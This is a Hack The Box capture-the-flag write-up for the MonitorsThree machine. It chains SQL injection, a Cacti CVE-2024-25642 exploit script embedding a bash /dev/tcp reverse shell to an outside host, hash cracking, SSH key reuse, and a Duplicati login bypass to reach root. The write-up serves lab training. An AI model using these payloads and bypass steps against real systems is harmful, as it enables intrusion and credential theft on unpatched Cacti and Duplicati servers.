
# HTB MonitorsThree — Writeup
![](images/0.png)
## 1. Enumeration

First, I started with an Nmap scan to identify the open ports and running services.
![](images/1.png)
```bash
┌─[iamwhoiam@stp369]─[~/MonitorsThree]
└──╼ $ sudo nmap -sC -sV -p- --min-rate 10000 10.129.231.115 -oA nmap.out
```

### Nmap Results

| Port | Service | Version               |
| ---- | ------- | --------------------- |
| 22   | SSH     | OpenSSH 8.9p1 Ubuntu  |
| 80   | HTTP    | nginx 1.18.0 (Ubuntu) |

The web server hosts a website titled **MonitorsThree - Networking Solutions**.

## 2. Virtual Host Enumeration

I added the target hostname to `/etc/hosts`.
![](images/2.png)
```bash
┌─[iamwhoiam@stp369]─[~/MonitorsThree]
└──╼ $ echo "10.129.231.115 monitorsthree.htb" | sudo tee -a /etc/hosts
```
![](images/4.png)
![](images/5.png)
Next, I used FFUF to discover virtual hosts.

```bash
┌─[iamwhoiam@stp369]─[~/MonitorsThree]
└──╼ $ ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -H "Host: FUZZ.monitorsthree.htb" -u http://monitorsthree.htb
```

After filtering the response size, I discovered another subdomain: `cacti`.

```bash
┌─[iamwhoiam@stp369]─[~/MonitorsThree]
└──╼ $ ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -H "Host: FUZZ.monitorsthree.htb" -u http://monitorsthree.htb -fs 13560
```
![](images/6.png)
I added the Cacti subdomain to `/etc/hosts`.

```bash
┌─[iamwhoiam@stp369]─[~/MonitorsThree]
└──╼ $ echo "10.129.231.115 cacti.monitorsthree.htb" | sudo tee -a /etc/hosts
```

Visiting `http://cacti.monitorsthree.htb` displayed a Cacti login page.
![](images/7.png)
## 3. SQL Injection

I had identified a possible blind SQL injection vulnerability in the web application. I saved the intercepted HTTP request in a file named `req` and tested it using SQLMap.

```bash
┌─[iamwhoiam@stp369]─[~/MonitorsThree]
└──╼ $ sqlmap -r req --dbs --risk 3 --level 5
```

SQLMap identified a stacked-query injection point:

```sql
username=';SELECT SLEEP(5)#
```

The backend DBMS was identified as MySQL (MariaDB fork).

The discovered databases were:

```text
information_schema
monitorsthree_db
```

Next, I enumerated the tables in `monitorsthree_db`.

```bash
┌─[iamwhoiam@stp369]─[~/MonitorsThree]
└──╼ $ sqlmap -r req -D monitorsthree_db --tables
```

The database contained these tables:

```text
changelog
customers
invoice_tasks
invoices
tasks
users
```

I then dumped the `users` table.

```bash
┌─[iamwhoiam@stp369]─[~/MonitorsThree]
└──╼ $ sqlmap -r reset.request -D monitorsthree_db -T users --dump
```

The dump revealed user information and password hashes. One of the accounts was:

| Username | Name           | Email                                                      | Password hash                      |
| -------- | -------------- | ---------------------------------------------------------- | ---------------------------------- |
| admin    | Marcus Higgins | [admin@monitorsthree.htb](mailto\:admin@monitorsthree.htb) | `31a181c8372e3afc59dab863430610e8` |

I submitted the hashes to CrackStation. The password for the admin account was recovered:

```text
Username: admin
Password: greencacti2001
```
![](images/8.png)
![](images/9.png)
## 4. Cacti — CVE-2024-25642

After logging into Cacti, I investigated the application version and searched for known vulnerabilities.

I identified **CVE-2024-25642**, an arbitrary file write vulnerability in Cacti's Package Import feature.

The vulnerability allows an authenticated user with the **Import Templates** permission to write arbitrary files, which can lead to remote code execution.

I used the Package Import functionality to upload a crafted package containing a PHP reverse shell.

### Creating the reverse shell package

I created a PHP script named `shell.php`. It generates a signed XML package containing the PHP payload.
![](images/12.png)
```php
<?php

$xmldata = "<xml>
   <files>
       <file>
           <name>resource/stp.php</name>
           <data>%s</data>
           <filesignature>%s</filesignature>
       </file>
   </files>
   <publickey>%s</publickey>
   <signature></signature>
</xml>";

$filedata = '<?php system("bash -c \'bash -i >& /dev/tcp/10.10.14.229/369 0>&1\'") ?>';

$keypair = openssl_pkey_new();
$public_key = openssl_pkey_get_details($keypair)["key"];

openssl_sign($filedata, $filesignature, $keypair, OPENSSL_ALGO_SHA256);

$data = sprintf(
    $xmldata,
    base64_encode($filedata),
    base64_encode($filesignature),
    base64_encode($public_key)
);

openssl_sign($data, $signature, $keypair, OPENSSL_ALGO_SHA256);

file_put_contents(
    "test.xml",
    str_replace(
        "<signature></signature>",
        "<signature>" . base64_encode($signature) . "</signature>",
        $data
    )
);

system("cat test.xml | gzip -9 > stp.xml.gz; rm test.xml");

?>
```

I executed the script:

```bash
┌─[iamwhoiam@stp369]─[~/MonitorsThree]
└──╼ $ php shell.php
```
![](images/13.png)
The source log shows both `stp1.xml.gz` and `stp.xml.gz` in the working directory. I used the generated gzip XML package in the Cacti Package Import process.

### Getting a reverse shell

I started a Netcat listener on my attack machine:
![](images/14.png)
```bash
┌─[iamwhoiam@stp369]─[~/MonitorsThree]
└──╼ $ sudo nc -lvnp 369
```

After importing the package and triggering the uploaded PHP file, I received a reverse shell.

```text
www-data@monitorsthree:~/html/cacti/resource$
```

I now had command execution as `www-data`.

## 5. Database Enumeration

From the reverse shell, I checked the web application files and connected to MariaDB using the Cacti database credentials.
![](images/15.png)
```bash
www-data@monitorsthree:~/html/cacti/resource$ mysql -u cactiuser -p
```

Password:

```text
cactiuser
```

I listed the databases:
![](images/16.png)
```sql
MariaDB [(none)]> show databases;
```

Then I selected the Cacti database:

```sql
MariaDB [(none)]> use cacti;
```

I listed the tables:
![](images/17.png)
```sql
MariaDB [cacti]> show tables;
```

Among the tables, `user_auth` looked interesting because it stores Cacti user authentication information.

I queried it:

```sql
MariaDB [cacti]> SELECT * FROM user_auth;
```

The output contained the password hashes for the Cacti accounts, including `admin`, `guest`, and `marcus`.

## 6. Cracking Marcus's Password

I copied Marcus's password hash and saved it in a file named `hash`.

I used Hashcat with mode `3200`, which is used for bcrypt hashes.
![](images/19.png)
```bash
┌─[iamwhoiam@stp369]─[~/MonitorsThree]
└──╼ $ hashcat hash -m 3200 --user /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt
```

Hashcat recovered Marcus's password:

```text
Username: marcus
Password: 12345678910
```

## 7. User Flag

I switched to Marcus using the recovered password.
![](images/20.png)
```bash
www-data@monitorsthree:~/html/cacti/resource$ su marcus
```

```text
Password: 12345678910
```

I moved to Marcus's home directory and read the user flag.

```bash
marcus@monitorsthree:/var/www/html/cacti/resource$ cd ~
marcus@monitorsthree:~$ cat user.txt
```

User flag:

```text
495601756c7d5b11cad9fef7b9ad87e5
```

## 8. SSH Access as Marcus

While enumerating Marcus's home directory, I found an `.ssh` directory containing a private key.
![](images/21.png)
```bash
marcus@monitorsthree:~$ cd .ssh
marcus@monitorsthree:~/.ssh$ ls -la
```

The directory contained:

```text
authorized_keys
id_rsa
id_rsa.pub
```

I copied the private key to my attack machine and set the correct permissions.

```bash
┌─[iamwhoiam@stp369]─[~/MonitorsThree]
└──╼ $ chmod 600 id_rsa
```

Then I connected over SSH:
![](images/22.png)
```bash
┌─[iamwhoiam@stp369]─[~/MonitorsThree]
└──╼ $ ssh -i id_rsa marcus@10.129.231.115
```

I successfully logged in as Marcus.

## 9. Duplicati Enumeration

After gaining SSH access, I enumerated `/opt`.

```bash
marcus@monitorsthree:~$ cd /opt
marcus@monitorsthree:/opt$ ls -la
```

I found these directories and files:

```text
backups
containerd
docker-compose.yml
duplicati
```

I checked the Duplicati directory:

```bash
marcus@monitorsthree:/opt$ cd duplicati
marcus@monitorsthree:/opt/duplicati$ ls
```

It contained a `config` directory.

I found the Duplicati configuration database at:

```text
/opt/duplicati/config/Duplicati-server.sqlite
```

I downloaded it to my attack machine using SCP.

```bash
┌─[iamwhoiam@stp369]─[~/MonitorsThree]
└──╼ $ scp -i id_rsa marcus@10.129.231.115:/opt/duplicati/config/Duplicati-server.sqlite .
```
![](images24.png)
## 10. Extracting Duplicati Configuration Values

I opened the SQLite database:
![](images/25.png)
```bash
┌─[iamwhoiam@stp369]─[~/MonitorsThree]
└──╼ $ sqlite3 Duplicati-server.sqlite
```

I listed the tables:

```sql
sqlite> .tables
```

The `Option` table contained the configuration values I needed.

```sql
sqlite> SELECT * FROM Option;
```

I found these two important values:

```text
server-passphrase:
Wb6e855L3sN9LTaCuwPXuautswTIQbekmMAr7BrK2Ho=

server-passphrase-salt:
xTfykWV1dATpFZvPhClEJLJzYA5A4L74hX7FK8XmY0I=
```

These values were useful for the Duplicati authentication bypass process.

## 11. Duplicati Authentication Bypass

I researched the Duplicati login mechanism and followed the authentication bypass approach described in the reference article:

[Duplicati — Bypassing Login Authentication with Server Passphrase](https://medium.com/@STarXT/duplicati-bypassing-login-authentication-with-server-passphrase-024d6991e9ee)

First, I decoded the Base64 server passphrase to its hexadecimal representation.

```bash
┌─[iamwhoiam@stp369]─[~/MonitorsThree]
└──╼ $ echo 'Wb6e855L3sN9LTaCuwPXuautswTIQbekmMAr7BrK2Ho=' | base64 -d | xxd -p -c 256
```

The resulting hexadecimal value was:

```text
59be9ef39e4bdec37d2d3682bb03d7b9abadb304c841b7a498c02bec1acad87a
```

Next, I intercepted the Duplicati login request using Burp Suite and examined the nonce returned by the server.
![](images/26.png)
![](images/27.png)
![](images/28.png)
![](images/29.png)
I used the following JavaScript in the Firefox developer console with CryptoJS:

```javascript
var saltedpwd = '59be9ef39e4bdec37d2d3682bb03d7b9abadb304c841b7a498c02bec1acad87a';

var noncedpwd = CryptoJS.SHA256(
    CryptoJS.enc.Hex.parse(
        CryptoJS.enc.Base64.parse('QuQZAsLwefz4UE70jHFk2yvMR248635Fd+0r/3U7uOU=') + saltedpwd
    )
).toString(CryptoJS.enc.Base64);

console.log(noncedpwd);
1qmOw4bN0V4RdIiqUc2N+HE9ro/mffTRQstEIXXxk84=
```
```
change the password to 1qmOw4bN0V4RdIiqUc2N+HE9ro/mffTRQstEIXXxk84= 
```
![](images/46.png)
The nonce value must be based on the nonce from the intercepted login response. I then used the generated value in the intercepted login request, URL-encoding the required characters before forwarding the request.

After completing the process, I gained access to the Duplicati web console.
![](images/30.png)

## 12. Abusing Duplicati Backup Functionality

Inside the Duplicati console, I found an existing backup configuration for Cacti.

I created a new backup using the following settings:

- Backup type: Configure a new backup
- Encryption: None
- ![](images/31.png)
- ![](images/32.png)
- Destination: `/source/opt/backups/`
- ![](images/34.png)
- ![](images/36.png)
- Source: `/source/root`
- ![](images/37.png)
- ![](images/38.png)
- Automatically run backups: Disabled

The `/source` directory provided access to the host filesystem through the Duplicati environment.

After saving the backup configuration, I selected **Run now** to execute it.
Once the backup completed, I opened the backup options and selected **Restore files**.
![](images/39.png)
I can see the files available in the backup:
There’s no SSH key, but I can get root.txt. I’ll check that and “Continue”. The next page asks where to restore the files. I’ll pick somewhere marcus can read:
![](images/40.png)
![](images/41.png)
![](images/42.png)
![](images/43.png)
I selected `root.txt` from the available files and restored it to `/tmp`, a directory Marcus could access.

## 13. Root Flag

After restoring the file, I read it from the SSH session.
![](images/44.png)
```bash
marcus@monitorsthree:/tmp$ cat root.txt
```

Root flag (as shown in the source output):

```text
f039facf************************
```

![](images/45.png)
## Conclusion

The MonitorsThree machine involved several stages:

1. **Enumeration:** Nmap and FFUF identified the exposed services and Cacti subdomain.
2. **Initial access:** A blind SQL injection vulnerability allowed database enumeration.
3. **Cacti exploitation:** CVE-2024-25642 allowed arbitrary file writing through Package Import, leading to a reverse shell as `www-data`.
4. **Privilege escalation to Marcus:** Cacti's `user_auth` table exposed a bcrypt hash that could be cracked to recover Marcus's password.
5. **SSH access:** Marcus's private SSH key provided persistent SSH access.
6. **Root access:** Duplicati's configuration values enabled authentication bypass, and its backup/restore functionality exposed `root.txt`.

**Key vulnerabilities and techniques:** Blind SQL Injection, Cacti CVE-2024-25642, bcrypt hash cracking, SSH private-key reuse, Duplicati authentication bypass, and backup/restore abuse.
